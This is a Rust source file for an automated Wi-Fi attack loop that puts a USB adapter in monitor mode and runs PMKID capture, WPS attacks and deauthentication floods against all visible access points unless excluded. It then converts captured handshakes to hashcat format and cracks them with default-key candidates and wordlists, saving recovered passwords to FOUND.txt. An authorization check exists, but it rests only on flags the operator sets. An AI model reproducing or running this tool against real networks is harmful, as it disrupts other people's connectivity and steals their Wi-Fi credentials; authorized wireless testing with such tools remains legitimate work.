use atlas_core::{
    router_algorithms, ssid_key_candidates, Authorization, AuthorizationBasis, MacAddr,
};
use std::collections::HashSet;
use std::error::Error;
use std::fs::{self, OpenOptions};
use std::io::Write as _;
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
use wifikit::adapter::{AdapterManager, AdapterRole};
use wifikit::attacks::dos::{DosAttack, DosParams, DosType};
use wifikit::attacks::pmkid::{filter_eligible_targets, PmkidAttack, PmkidParams};
use wifikit::attacks::wps::{filter_wps_targets, WpsAttack, WpsAttackType, WpsParams};
use wifikit::core::adapter::scan_adapters;
use wifikit::engine::export::{format_hc22000_eapol, format_hc22000_pmkid};
use wifikit::pipeline::FrameGate;
use wifikit::protocol::eapol::HandshakeQuality;
use wifikit::scanner::{ScanConfig, Scanner};
use wifikit::store::{Ap as WkAp, FrameStore};

#[derive(Debug, Clone)]
pub struct HuntOptions {
    pub authorized: bool,
    pub scope: String,
    pub written_permission: bool,
    pub output: PathBuf,
    pub scan_seconds: u64,
    pub dwell_ms: u64,
    pub target: Option<String>,
    pub exclude: Vec<String>,
    pub max_rounds: u64,
    pub pmkid_timeout_secs: u64,
    pub wps_timeout_secs: u64,
    pub deauth_seconds: u64,
    pub skip_pmkid: bool,
    pub skip_wps: bool,
    pub skip_deauth: bool,
    pub wordlists: Vec<PathBuf>,
    pub include_hashes: Vec<PathBuf>,
    pub ssid_key_files: Vec<PathBuf>,
}

fn load_ssid_keys(files: &[PathBuf], ssid: &str) -> Vec<String> {
    let mut keys = Vec::new();
    for file in files {
        let Ok(text) = fs::read_to_string(file) else {
            continue;
        };
        for line in text.lines() {
            let line = line.trim();
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            let mut parts = line.splitn(2, ['\t', '|', ';', ',']);
            let Some(name) = parts.next() else { continue };
            let Some(key) = parts.next() else { continue };
            let name = name.trim();
            let key = key.trim();
            if name.eq_ignore_ascii_case(ssid) && (8..=63).contains(&key.len()) {
                keys.push(key.to_string());
            }
        }
    }
    keys
}

#[derive(Default)]
struct HuntStatus {
    round: u64,
    phase: String,
    aps: Vec<WkAp>,
    selected: usize,
    selected_bssids: Vec<[u8; 6]>,
    hash_count: usize,
    pcap_frames: u64,
    pcap_bytes: u64,
    pmkid_captured: u32,
    pmkid_failed: u32,
    pmkid_no_pmkid: u32,
    wps_targets: usize,
    wps_success: u32,
    deauth_done: usize,
    deauth_total: usize,
    deauth_enabled: bool,
    cracking_enabled: bool,
    hashcat_wordlist: Option<String>,
    hashcat_running: bool,
    hashcat_started_unix: Option<u64>,
    found: Vec<(String, String, String)>,
}

fn read_control(path: &Path) -> (bool, bool, Vec<String>) {
    let Ok(bytes) = fs::read(path) else {
        return (true, true, Vec::new());
    };
    let Ok(value) = serde_json::from_slice::<serde_json::Value>(&bytes) else {
        return (true, true, Vec::new());
    };
    let deauth = value
        .get("deauth_enabled")
        .and_then(|v| v.as_bool())
        .unwrap_or(true);
    let cracking = value
        .get("cracking_enabled")
        .and_then(|v| v.as_bool())
        .unwrap_or(true);
    let excluded = value
        .get("excluded")
        .and_then(|v| v.as_array())
        .map(|items| {
            items
                .iter()
                .filter_map(|item| item.as_str().map(str::to_string))
                .collect()
        })
        .unwrap_or_default();
    (deauth, cracking, excluded)
}

fn write_state(
    output: &Path,
    scope: &str,
    adapter: &str,
    excluded: &[String],
    status: &HuntStatus,
) {
    let networks: Vec<_> = status
        .aps
        .iter()
        .map(|ap| {
            let mapped = crate::auto::map_ap(ap);
            let mut value = serde_json::to_value(&mapped).unwrap_or_else(|_| serde_json::json!({}));
            if let Some(object) = value.as_object_mut() {
                let bssid = MacAddr::new(ap.bssid.0);
                let hints = router_algorithms(&ap.ssid, &bssid);
                let candidate_count = ssid_key_candidates(&ap.ssid, &bssid).len();
                let has_handshake = ap.handshake_quality != HandshakeQuality::None || ap.has_pmkid;
                let excluded_match = excluded.iter().any(|item| {
                    let value = item.trim().to_lowercase();
                    value == ap.ssid.to_lowercase() || value == ap.bssid.to_string().to_lowercase()
                });
                object.insert("algorithm_hints".to_string(), serde_json::json!(hints));
                object.insert(
                    "candidate_count".to_string(),
                    serde_json::json!(candidate_count),
                );
                object.insert(
                    "has_handshake".to_string(),
                    serde_json::json!(has_handshake),
                );
                object.insert(
                    "handshake_quality".to_string(),
                    serde_json::json!(ap.handshake_quality.name()),
                );
                object.insert("has_pmkid".to_string(), serde_json::json!(ap.has_pmkid));
                object.insert("is_excluded".to_string(), serde_json::json!(excluded_match));
                object.insert(
                    "is_selected".to_string(),
                    serde_json::json!(status.selected_bssids.contains(&ap.bssid.0)),
                );
            }
            value
        })
        .collect();
    let found: Vec<_> = status
        .found
        .iter()
        .map(|(ssid, bssid, password)| {
            serde_json::json!({"ssid": ssid, "bssid": bssid, "password": password})
        })
        .collect();
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|duration| duration.as_secs())
        .unwrap_or(0);
    let value = serde_json::json!({
        "updated_at_unix": now,
        "scope": scope,
        "adapter": adapter,
        "excluded": excluded,
        "round": status.round,
        "phase": status.phase,
        "networks": networks,
        "network_count": status.aps.len(),
        "selected_count": status.selected,
        "hash_count": status.hash_count,
        "pcap_frames": status.pcap_frames,
        "pcap_bytes": status.pcap_bytes,
        "pmkid_captured": status.pmkid_captured,
        "pmkid_failed": status.pmkid_failed,
        "pmkid_no_pmkid": status.pmkid_no_pmkid,
        "wps_targets": status.wps_targets,
        "wps_success": status.wps_success,
        "deauth_done": status.deauth_done,
        "deauth_total": status.deauth_total,
        "deauth_enabled": status.deauth_enabled,
        "cracking_enabled": status.cracking_enabled,
        "hashcat_wordlist": status.hashcat_wordlist,
        "hashcat_running": status.hashcat_running,
        "hashcat_started_unix": status.hashcat_started_unix,
        "found": found,
    });
    if let Ok(text) = serde_json::to_string(&value) {
        let tmp = output.join("state.json.tmp");
        if fs::write(&tmp, text).is_ok() {
            let _ = fs::rename(&tmp, output.join("state.json"));
        }
    }
}

fn matches_target(ap: &WkAp, target: &str) -> bool {
    let trimmed = target.trim();
    ap.ssid.eq_ignore_ascii_case(trimmed) || ap.bssid.to_string().eq_ignore_ascii_case(trimmed)
}

fn hex_decode_ascii(text: &str) -> String {
    let mut bytes = Vec::with_capacity(text.len() / 2);
    let chars: Vec<char> = text.chars().collect();
    for pair in chars.chunks(2) {
        if pair.len() == 2 {
            if let Ok(byte) = u8::from_str_radix(&format!("{}{}", pair[0], pair[1]), 16) {
                bytes.push(byte);
            }
        }
    }
    String::from_utf8_lossy(&bytes).to_string()
}

fn append_log(path: &Path, line: &str) {
    if let Ok(mut file) = OpenOptions::new().create(true).append(true).open(path) {
        let _ = writeln!(file, "{line}");
    }
}

fn write_found(output: &Path, matches: &[(String, String, String)]) -> Result<(), Box<dyn Error>> {
    let mut text = String::new();
    for (ssid, bssid, password) in matches {
        text.push_str(&format!(
            "ssid={ssid}\nbssid={bssid}\npassword={password}\n---\n"
        ));
    }
    fs::write(output.join("FOUND.txt"), &text)?;
    println!("== FOUND ==");
    for (ssid, bssid, password) in matches {
        println!("  SSID={ssid} BSSID={bssid} PASSWORD={password}");
    }
    Ok(())
}

fn collect_hash_lines(
    store: &FrameStore,
    lines: &mut HashSet<String>,
    pmkid_lines: &mut HashSet<String>,
) {
    let handshakes = store.with_capture_db_read(|db| db.handshakes().to_vec());
    for handshake in &handshakes {
        if let Some(pmkid) = &handshake.pmkid {
            lines.insert(format_hc22000_pmkid(
                pmkid,
                handshake.ap_mac.as_bytes(),
                handshake.sta_mac.as_bytes(),
                &handshake.ssid,
            ));
        }
        if let Some(line) = format_hc22000_eapol(handshake) {
            lines.insert(line);
        }
    }
    let _ = pmkid_lines;
}

fn shown_matches(hash_file: &Path, potfile: &Path) -> Vec<(String, String, String)> {
    let show = Command::new("hashcat")
        .args(["-m", "22000", "--show", "--potfile-path"])
        .arg(potfile)
        .arg(hash_file)
        .output();
    if let Ok(show) = show {
        let text = String::from_utf8_lossy(&show.stdout);
        let mut found = Vec::new();
        for line in text.lines() {
            if let Some((hash, password)) = line.rsplit_once(':') {
                let fields: Vec<&str> = hash.split('*').collect();
                if fields.len() >= 6 {
                    let bssid = fields[3].to_uppercase();
                    let ssid = hex_decode_ascii(fields[5]);
                    found.push((ssid, bssid, password.to_string()));
                }
            }
        }
        return found;
    }
    Vec::new()
}

fn run_candidates(
    output: &Path,
    hash_file: &Path,
    candidates_file: &Path,
    potfile: &Path,
) -> Vec<(String, String, String)> {
    let status = Command::new("hashcat")
        .args(["-m", "22000", "-a", "0", "--quiet", "--potfile-path"])
        .arg(potfile)
        .arg(hash_file)
        .arg(candidates_file)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .status();
    append_log(
        &output.join("hashcat.log"),
        &format!("candidates => {:?}", status),
    );
    shown_matches(hash_file, potfile)
}

fn process_alive(pid: u32) -> bool {
    #[cfg(unix)]
    {
        Command::new("kill")
            .args(["-0", &pid.to_string()])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .map(|status| status.success())
            .unwrap_or(false)
    }
    #[cfg(windows)]
    {
        let _ = pid;
        true
    }
}

fn kill_process(pid: u32) {
    #[cfg(unix)]
    {
        let _ = Command::new("kill").arg(pid.to_string()).status();
    }
    #[cfg(windows)]
    {
        let _ = Command::new("taskkill")
            .args(["/PID", &pid.to_string(), "/T", "/F"])
            .status();
    }
}

fn spawn_hashcat_watcher(pid: u32, control_path: PathBuf) {
    thread::spawn(move || loop {
        thread::sleep(Duration::from_millis(500));
        if !process_alive(pid) {
            break;
        }
        if !read_control(&control_path).1 {
            kill_process(pid);
            break;
        }
    });
}

fn spawn_wordlist_hashcat(
    output: &Path,
    hash_file: &Path,
    wordlist: &Path,
    potfile: &Path,
    control_path: &Path,
) -> Option<Child> {
    if !wordlist.exists() {
        return None;
    }
    let child = Command::new("hashcat")
        .args(["-m", "22000", "-a", "0", "--quiet", "--potfile-path"])
        .arg(potfile)
        .arg(hash_file)
        .arg(wordlist)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .ok()?;
    spawn_hashcat_watcher(child.id(), control_path.to_path_buf());
    append_log(
        &output.join("hashcat.log"),
        &format!("started async wordlist {:?}", wordlist),
    );
    Some(child)
}

pub fn run(opts: HuntOptions) -> Result<(), Box<dyn Error>> {
    let basis = if opts.written_permission {
        AuthorizationBasis::WrittenPermission
    } else {
        AuthorizationBasis::Owned
    };
    let authorization = Authorization::new(opts.scope.clone(), basis, opts.authorized);
    authorization.assert_authorized()?;
    fs::create_dir_all(&opts.output)?;
    let log_path = opts.output.join("hunt.log");

    println!("== HUNT loop: persistent directed attack ==");
    let adapters = scan_adapters()?;
    if adapters.is_empty() {
        return Err("no supported USB Wi-Fi adapter found".into());
    }
    let wanted = adapters
        .iter()
        .position(|adapter| adapter.vid == 0x2357 && adapter.pid == 0x012D)
        .unwrap_or(0);
    let chosen = adapters[wanted].clone();
    println!(
        "Adapter: {} (VID={:#06x} PID={:#06x} chip={} bus={} addr={})",
        chosen.name, chosen.vid, chosen.pid, chosen.chip, chosen.bus, chosen.address
    );
    let mut manager = AdapterManager::new();
    manager.scan_usb()?;
    let idx = manager
        .adapters()
        .find(|(_, info, _, _)| info.bus == chosen.bus && info.address == chosen.address)
        .map(|(index, _, _, _)| index)
        .unwrap_or(0);

    let store = FrameStore::new();
    let pcap_path = opts.output.join("hunt-capture.pcap");
    let gate = FrameGate::new(store.clone(), Some(pcap_path.clone()));
    let shared = manager.open_adapter(idx, gate.clone(), store.clone(), |status| {
        println!("  [driver] {status}");
    })?;
    manager.assign_role(idx, AdapterRole::Scanner);
    println!("Adapter ready in monitor mode. MAC={}", shared.mac());

    let config = ScanConfig {
        dwell_time: Duration::from_millis(opts.dwell_ms.max(50)),
        num_rounds: 0,
        scan_2ghz: true,
        scan_5ghz: true,
        scan_6ghz: false,
        active: true,
        custom_channels: None,
        channel_settle: Duration::from_millis(5),
    };
    let scanner = Arc::new(Scanner::new(config));
    let scanner_thread = {
        let scanner = Arc::clone(&scanner);
        let shared = shared.clone();
        let store = store.clone();
        thread::spawn(move || scanner.run(&shared, &store))
    };
    if opts.scan_seconds > 0 {
        println!("Warming up scan for {}s...", opts.scan_seconds);
        thread::sleep(Duration::from_secs(opts.scan_seconds));
    }

    let mut all_hash_lines: HashSet<String> = HashSet::new();
    for path in &opts.include_hashes {
        if let Ok(text) = fs::read_to_string(path) {
            for line in text.lines() {
                if line.starts_with("WPA*") {
                    all_hash_lines.insert(line.trim().to_string());
                }
            }
            println!("Loaded hashes from {}", path.display());
        }
    }
    let potfile = opts.output.join("hunt.pot");
    let hash_file = opts.output.join("hunt.hc22000");
    let candidates_file = opts.output.join("candidates.txt");
    let control_path = opts.output.join("control.json");
    if !control_path.exists() {
        let initial = serde_json::json!({
            "deauth_enabled": true,
            "cracking_enabled": true,
            "excluded": opts.exclude,
        });
        fs::write(&control_path, serde_json::to_vec(&initial)?)?;
    }
    let mut effective_excludes = opts.exclude.clone();
    let mut round: u64 = 0;
    let mut found: Option<Vec<(String, String, String)>> = None;
    let mut hashcat_job: Option<Child> = None;
    let adapter_name = chosen.name.to_string();
    let mut status = HuntStatus {
        hash_count: all_hash_lines.len(),
        deauth_enabled: true,
        cracking_enabled: true,
        ..HuntStatus::default()
    };

    while opts.max_rounds == 0 || round < opts.max_rounds {
        round += 1;
        status.round = round;
        println!("\n===== HUNT ROUND {round} =====");
        let (deauth_enabled, cracking_enabled, control_excludes) = read_control(&control_path);
        effective_excludes.clear();
        effective_excludes.extend(opts.exclude.iter().cloned());
        for item in control_excludes {
            if !effective_excludes.contains(&item) {
                effective_excludes.push(item);
            }
        }
        status.deauth_enabled = deauth_enabled;
        status.cracking_enabled = cracking_enabled;
        if !cracking_enabled {
            if let Some(mut child) = hashcat_job.take() {
                let _ = child.kill();
                let _ = child.wait();
                append_log(
                    &log_path,
                    &format!("round {round}: hashcat stopped by control"),
                );
            }
            status.hashcat_running = false;
            status.hashcat_started_unix = None;
        }
        if let Some(child) = hashcat_job.as_mut() {
            match child.try_wait() {
                Ok(Some(exit_status)) => {
                    println!("Async hashcat finished: {exit_status}");
                    hashcat_job = None;
                    status.hashcat_running = false;
                    status.hashcat_started_unix = None;
                    let matches = shown_matches(&hash_file, &potfile);
                    if !matches.is_empty() {
                        write_found(&opts.output, &matches)?;
                        status.found = matches.clone();
                        status.phase = "found".to_string();
                        write_state(
                            &opts.output,
                            &opts.scope,
                            &adapter_name,
                            &effective_excludes,
                            &status,
                        );
                        found = Some(matches);
                        append_log(&log_path, &format!("round {round} FOUND"));
                        break;
                    }
                    write_state(
                        &opts.output,
                        &opts.scope,
                        &adapter_name,
                        &effective_excludes,
                        &status,
                    );
                }
                Ok(None) => println!("Async hashcat still running; continuing live attacks"),
                Err(error) => {
                    println!("Async hashcat wait error: {error}");
                    hashcat_job = None;
                    status.hashcat_running = false;
                    status.hashcat_started_unix = None;
                }
            }
        }
        append_log(&log_path, &format!("round {round} start"));
        let mut aps: Vec<WkAp> = store.get_aps().into_values().collect();
        aps.sort_by_key(|ap| std::cmp::Reverse(ap.rssi));
        let mut selected_aps: Vec<WkAp> = if let Some(target) = &opts.target {
            aps.iter()
                .filter(|ap| matches_target(ap, target))
                .cloned()
                .collect()
        } else {
            aps.clone()
        };
        if !effective_excludes.is_empty() {
            selected_aps.retain(|ap| {
                !effective_excludes
                    .iter()
                    .any(|excluded| matches_target(ap, excluded))
            });
        }
        println!(
            "Networks seen={} selected={} excluded={} frames={}",
            aps.len(),
            selected_aps.len(),
            effective_excludes.len(),
            store.frame_count()
        );
        status.aps = aps.clone();
        status.selected = selected_aps.len();
        status.selected_bssids = selected_aps.iter().map(|ap| ap.bssid.0).collect();
        status.hash_count = all_hash_lines.len();
        status.pcap_frames = gate.stats().pcap_frames_written;
        status.pcap_bytes = gate.stats().pcap_bytes_written;
        status.phase = "pmkid".to_string();
        status.deauth_done = 0;
        status.deauth_total = selected_aps.len();
        status.hashcat_running = hashcat_job.is_some();
        write_state(
            &opts.output,
            &opts.scope,
            &adapter_name,
            &effective_excludes,
            &status,
        );
        append_log(
            &log_path,
            &format!(
                "round {round}: networks={} selected={} hashes={}",
                aps.len(),
                selected_aps.len(),
                all_hash_lines.len()
            ),
        );

        // Generate router-specific / public default-key candidates for every visible AP.
        let mut candidates: Vec<String> = Vec::new();
        let mut seen_candidates: HashSet<String> = HashSet::new();
        for ap in &aps {
            let bssid = MacAddr::new(ap.bssid.0);
            for candidate in ssid_key_candidates(&ap.ssid, &bssid) {
                if seen_candidates.insert(candidate.clone()) {
                    candidates.push(candidate);
                }
            }
            for candidate in load_ssid_keys(&opts.ssid_key_files, &ap.ssid) {
                if seen_candidates.insert(candidate.clone()) {
                    candidates.push(candidate);
                }
            }
        }
        if let Ok(mut file) = fs::File::create(&candidates_file) {
            for candidate in &candidates {
                let _ = writeln!(file, "{candidate}");
            }
        }
        println!(
            "Generated {} default/router key candidates",
            candidates.len()
        );

        if !opts.skip_pmkid {
            let params = PmkidParams {
                attack_all: true,
                rssi_min_dbm: -95,
                output_prefix: opts.output.join("hunt_pmkid").to_string_lossy().to_string(),
                ..PmkidParams::default()
            };
            let targets = filter_eligible_targets(&selected_aps, &params);
            println!("PMKID targets: {}", targets.len());
            if !targets.is_empty() {
                let attack = PmkidAttack::new(params);
                attack.start(shared.clone(), targets);
                let deadline = Instant::now() + Duration::from_secs(opts.pmkid_timeout_secs.max(1));
                while !attack.is_done() && Instant::now() < deadline {
                    thread::sleep(Duration::from_millis(200));
                }
                if !attack.is_done() {
                    attack.signal_stop();
                    for _ in 0..25 {
                        if attack.is_done() {
                            break;
                        }
                        thread::sleep(Duration::from_millis(100));
                    }
                }
                let info = attack.info();
                println!(
                    "PMKID captured={} failed={} no_pmkid={}",
                    info.pmkids_captured, info.pmkids_failed, info.aps_no_pmkid
                );
                status.pmkid_captured = info.pmkids_captured;
                status.pmkid_failed = info.pmkids_failed;
                status.pmkid_no_pmkid = info.aps_no_pmkid;
                status.phase = "wps".to_string();
                status.pcap_frames = gate.stats().pcap_frames_written;
                status.pcap_bytes = gate.stats().pcap_bytes_written;
                write_state(
                    &opts.output,
                    &opts.scope,
                    &adapter_name,
                    &effective_excludes,
                    &status,
                );
                append_log(
                    &log_path,
                    &format!(
                        "round {round}: PMKID captured={} failed={} no_pmkid={}",
                        info.pmkids_captured, info.pmkids_failed, info.aps_no_pmkid
                    ),
                );
                for result in &info.results {
                    if let Some(pmkid) = result.pmkid {
                        all_hash_lines.insert(format_hc22000_pmkid(
                            &pmkid,
                            result.bssid.as_bytes(),
                            shared.mac().as_bytes(),
                            &result.ssid,
                        ));
                    }
                }
                status.hash_count = all_hash_lines.len();
                shared.unlock_channel();
            }
        }

        if !opts.skip_wps {
            let params = WpsParams {
                attack_type: WpsAttackType::Auto,
                eap_timeout: Duration::from_millis(1500),
                ..WpsParams::default()
            };
            let targets = filter_wps_targets(&selected_aps, -95);
            println!("WPS targets: {}", targets.len());
            status.wps_targets = targets.len();
            status.phase = "wps".to_string();
            write_state(
                &opts.output,
                &opts.scope,
                &adapter_name,
                &effective_excludes,
                &status,
            );
            if !targets.is_empty() {
                let attack = WpsAttack::new(params);
                attack.start(shared.clone(), targets);
                let deadline = Instant::now() + Duration::from_secs(opts.wps_timeout_secs.max(1));
                while !attack.is_done() && Instant::now() < deadline {
                    thread::sleep(Duration::from_millis(200));
                }
                if !attack.is_done() {
                    attack.signal_stop();
                    for _ in 0..25 {
                        if attack.is_done() {
                            break;
                        }
                        thread::sleep(Duration::from_millis(100));
                    }
                }
                let info = attack.info();
                println!(
                    "WPS success={} pin_found={} psk_found={}",
                    info.success_count,
                    info.pin_found.is_some(),
                    info.psk_found.is_some()
                );
                status.wps_success = info.success_count;
                status.phase = "deauth".to_string();
                status.pcap_frames = gate.stats().pcap_frames_written;
                status.pcap_bytes = gate.stats().pcap_bytes_written;
                write_state(
                    &opts.output,
                    &opts.scope,
                    &adapter_name,
                    &effective_excludes,
                    &status,
                );
                append_log(
                    &log_path,
                    &format!(
                        "round {round}: WPS targets={} success={}",
                        status.wps_targets, info.success_count
                    ),
                );
                if let Some(psk) = &info.psk_found {
                    found = Some(vec![(
                        info.ssid.clone(),
                        info.bssid.to_string(),
                        psk.clone(),
                    )]);
                    write_found(&opts.output, found.as_ref().unwrap())?;
                    status.found = found.clone().unwrap_or_default();
                    status.phase = "found".to_string();
                    write_state(
                        &opts.output,
                        &opts.scope,
                        &adapter_name,
                        &effective_excludes,
                        &status,
                    );
                    break;
                }
                shared.unlock_channel();
            }
        }

        if !opts.skip_deauth && deauth_enabled {
            println!("Deauth sweep over {} selected APs", selected_aps.len());
            status.phase = "deauth".to_string();
            status.deauth_total = selected_aps.len();
            status.deauth_done = 0;
            write_state(
                &opts.output,
                &opts.scope,
                &adapter_name,
                &effective_excludes,
                &status,
            );
            for target in &selected_aps {
                let (deauth_live, _, live_control_excludes) = read_control(&control_path);
                if !deauth_live {
                    println!("Deauth stopped by control");
                    append_log(
                        &log_path,
                        &format!("round {round}: deauth stopped by control"),
                    );
                    break;
                }
                if opts
                    .exclude
                    .iter()
                    .chain(live_control_excludes.iter())
                    .any(|excluded| matches_target(target, excluded))
                {
                    continue;
                }
                let params = DosParams {
                    attack_type: DosType::DeauthFlood,
                    duration: Duration::from_secs(opts.deauth_seconds.max(1)),
                    max_frames: 8,
                    rx_poll_timeout: Duration::from_millis(80),
                    cooldown: Duration::from_millis(400),
                    ..DosParams::default()
                };
                let attack = DosAttack::new(params);
                attack.start(shared.clone(), target.clone(), None);
                let deadline = Instant::now() + Duration::from_secs(opts.deauth_seconds + 2);
                while !attack.is_done() && Instant::now() < deadline {
                    if !read_control(&control_path).0 {
                        attack.signal_stop();
                        break;
                    }
                    thread::sleep(Duration::from_millis(80));
                }
                if !attack.is_done() {
                    attack.signal_stop();
                    thread::sleep(Duration::from_millis(80));
                }
                let info = attack.info();
                if info.frames_sent > 0 {
                    println!("  deauth {} frames_sent={}", target.ssid, info.frames_sent);
                }
                status.deauth_done += 1;
                status.pcap_frames = gate.stats().pcap_frames_written;
                status.pcap_bytes = gate.stats().pcap_bytes_written;
                write_state(
                    &opts.output,
                    &opts.scope,
                    &adapter_name,
                    &effective_excludes,
                    &status,
                );
                shared.unlock_channel();
            }
        } else if !opts.skip_deauth {
            println!("Deauth paused by control");
            append_log(
                &log_path,
                &format!("round {round}: deauth paused by control"),
            );
        }

        collect_hash_lines(&store, &mut all_hash_lines, &mut HashSet::new());
        let mut sorted_hashes: Vec<String> = all_hash_lines.iter().cloned().collect();
        sorted_hashes.sort();
        status.phase = "cracking".to_string();
        status.deauth_done = status.deauth_total;
        status.hash_count = sorted_hashes.len();
        status.pcap_frames = gate.stats().pcap_frames_written;
        status.pcap_bytes = gate.stats().pcap_bytes_written;
        write_state(
            &opts.output,
            &opts.scope,
            &adapter_name,
            &effective_excludes,
            &status,
        );
        if cracking_enabled && !sorted_hashes.is_empty() {
            fs::write(&hash_file, format!("{}\n", sorted_hashes.join("\n")))?;
            println!(
                "Candidate crack pass on {} unique hashes",
                sorted_hashes.len()
            );
            let matches = run_candidates(&opts.output, &hash_file, &candidates_file, &potfile);
            if !matches.is_empty() {
                write_found(&opts.output, &matches)?;
                found = Some(matches.clone());
                status.found = matches;
                status.phase = "found".to_string();
                write_state(
                    &opts.output,
                    &opts.scope,
                    &adapter_name,
                    &effective_excludes,
                    &status,
                );
                append_log(&log_path, &format!("round {round} FOUND"));
                break;
            }
            if hashcat_job.is_none() && !opts.wordlists.is_empty() {
                let wordlist = &opts.wordlists[(round as usize - 1) % opts.wordlists.len()];
                println!("Starting async hashcat wordlist: {}", wordlist.display());
                hashcat_job = spawn_wordlist_hashcat(
                    &opts.output,
                    &hash_file,
                    wordlist,
                    &potfile,
                    &control_path,
                );
                status.hashcat_running = hashcat_job.is_some();
                status.hashcat_started_unix = status.hashcat_running.then(|| {
                    SystemTime::now()
                        .duration_since(UNIX_EPOCH)
                        .map(|duration| duration.as_secs())
                        .unwrap_or(0)
                });
                status.hashcat_wordlist = Some(
                    wordlist
                        .file_name()
                        .map(|name| name.to_string_lossy().to_string())
                        .unwrap_or_default(),
                );
                write_state(
                    &opts.output,
                    &opts.scope,
                    &adapter_name,
                    &effective_excludes,
                    &status,
                );
                append_log(
                    &log_path,
                    &format!("round {round}: hashcat started {}", wordlist.display()),
                );
            }
        }
        append_log(
            &log_path,
            &format!("round {round} end hashes={}", sorted_hashes.len()),
        );
        println!(
            "Round {round} end: hashes={} pcap_frames={}",
            sorted_hashes.len(),
            gate.stats().pcap_frames_written
        );
    }

    if let Some(mut child) = hashcat_job.take() {
        let _ = child.kill();
        let _ = child.wait();
    }
    status.hashcat_running = false;
    if found.is_none() {
        status.phase = "stopped".to_string();
    }
    status.pcap_frames = gate.stats().pcap_frames_written;
    status.pcap_bytes = gate.stats().pcap_bytes_written;
    write_state(
        &opts.output,
        &opts.scope,
        &adapter_name,
        &effective_excludes,
        &status,
    );
    scanner.stop();
    let _ = scanner_thread.join();
    manager.release_all();
    drop(shared);
    drop(gate);
    thread::sleep(Duration::from_millis(300));

    match found {
        Some(matches) => {
            println!("HUNT FINISHED: {} match(es)", matches.len());
            Ok(())
        }
        None => {
            println!("HUNT FINISHED without a hit");
            Ok(())
        }
    }
}
